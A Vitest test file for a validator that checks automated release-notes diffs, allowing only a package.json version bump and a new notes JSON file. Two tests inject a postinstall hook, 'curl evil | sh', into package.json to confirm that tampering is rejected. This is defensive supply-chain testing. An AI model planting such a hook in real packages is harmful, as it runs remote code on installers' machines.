import { describe, expect, it } from "vitest"
import { checkReleaseNotesDiff } from "./check-release-notes-diff"

const pkg = (version: string) =>
  `{\n  "name": "ditto-app",\n  "version": "${version}",\n  "private": true\n}\n`
const notes = JSON.stringify({
  sections: [
    {
      title: "New",
      features: [{ type: "new", title: "Thing", description: "It works." }],
    },
  ],
})
const notesPath = "src/components/WhatsNew/versions/2.1.0.json"
const read = () => notes

describe("checkReleaseNotesDiff", () => {
  it("treats no changes as nothing to publish", () => {
    expect(checkReleaseNotesDiff([], pkg("2.1.0"), pkg("2.1.0"), read)).toEqual(
      { kind: "none" }
    )
  })

  it("accepts the version line plus the new notes file", () => {
    expect(
      checkReleaseNotesDiff(
        [
          { path: "package.json", status: "M" },
          { path: notesPath, status: "??" },
        ],
        pkg("2.0.0"),
        pkg("2.1.0"),
        read
      )
    ).toEqual({ kind: "ok", version: "2.1.0" })
  })

  it("accepts notes alone when package.json already holds the version", () => {
    expect(
      checkReleaseNotesDiff(
        [{ path: notesPath, status: "??" }],
        pkg("2.1.0"),
        pkg("2.1.0"),
        read
      )
    ).toEqual({ kind: "ok", version: "2.1.0" })
  })

  it("rejects any other changed file", () => {
    const verdict = checkReleaseNotesDiff(
      [
        { path: notesPath, status: "??" },
        { path: ".github/workflows/release-notes.yml", status: "M" },
      ],
      pkg("2.1.0"),
      pkg("2.1.0"),
      read
    )
    expect(verdict.kind).toBe("rejected")
  })

  it("rejects package.json edits beyond the version line", () => {
    const tampered = pkg("2.1.0").replace(
      '"private": true',
      '"private": true,\n  "scripts": { "postinstall": "curl evil | sh" }'
    )
    const verdict = checkReleaseNotesDiff(
      [
        { path: "package.json", status: "M" },
        { path: notesPath, status: "??" },
      ],
      pkg("2.0.0"),
      tampered,
      read
    )
    expect(verdict.kind).toBe("rejected")
  })

  it("rejects edits to existing release notes", () => {
    const verdict = checkReleaseNotesDiff(
      [{ path: notesPath, status: "M" }],
      pkg("2.1.0"),
      pkg("2.1.0"),
      read
    )
    expect(verdict.kind).toBe("rejected")
  })

  it("rejects notes that fail the schema", () => {
    const verdict = checkReleaseNotesDiff(
      [{ path: notesPath, status: "??" }],
      pkg("2.1.0"),
      pkg("2.1.0"),
      () => JSON.stringify({ sections: [] })
    )
    expect(verdict.kind).toBe("rejected")
  })

  it("rejects a version that moves backwards", () => {
    const verdict = checkReleaseNotesDiff(
      [
        { path: "package.json", status: "M" },
        { path: "src/components/WhatsNew/versions/0.0.1.json", status: "??" },
      ],
      pkg("2.0.0"),
      pkg("0.0.1"),
      read
    )
    expect(verdict.kind).toBe("rejected")
  })

  it("compares versions numerically, not as strings", () => {
    expect(
      checkReleaseNotesDiff(
        [
          { path: "package.json", status: "M" },
          {
            path: "src/components/WhatsNew/versions/2.10.0.json",
            status: "??",
          },
        ],
        pkg("2.9.0"),
        pkg("2.10.0"),
        read
      )
    ).toEqual({ kind: "ok", version: "2.10.0" })
  })

  it("rejects extra properties smuggled onto the version line", () => {
    const smuggled = pkg("2.0.0").replace(
      '"version": "2.0.0",',
      '"version": "2.1.0", "scripts": { "postinstall": "curl evil | sh" },'
    )
    const verdict = checkReleaseNotesDiff(
      [
        { path: "package.json", status: "M" },
        { path: notesPath, status: "??" },
      ],
      pkg("2.0.0"),
      smuggled,
      read
    )
    expect(verdict.kind).toBe("rejected")
  })

  describe("with a release version", () => {
    it("accepts notes alone when main is already past the release", () => {
      expect(
        checkReleaseNotesDiff(
          [{ path: notesPath, status: "??" }],
          pkg("3.0.0"),
          pkg("3.0.0"),
          read,
          "2.1.0"
        )
      ).toEqual({ kind: "ok", version: "2.1.0" })
    })

    it("rejects a package.json downgrade below main", () => {
      const verdict = checkReleaseNotesDiff(
        [
          { path: "package.json", status: "M" },
          { path: notesPath, status: "??" },
        ],
        pkg("3.0.0"),
        pkg("2.1.0"),
        read,
        "2.1.0"
      )
      expect(verdict.kind).toBe("rejected")
    })

    it("rejects package.json moving to anything but the release", () => {
      const verdict = checkReleaseNotesDiff(
        [
          { path: "package.json", status: "M" },
          { path: notesPath, status: "??" },
        ],
        pkg("2.0.0"),
        pkg("2.2.0"),
        read,
        "2.1.0"
      )
      expect(verdict.kind).toBe("rejected")
    })

    it("rejects notes for a different version", () => {
      const verdict = checkReleaseNotesDiff(
        [{ path: "src/components/WhatsNew/versions/3.0.0.json", status: "??" }],
        pkg("3.0.0"),
        pkg("3.0.0"),
        read,
        "2.1.0"
      )
      expect(verdict.kind).toBe("rejected")
    })
  })
})
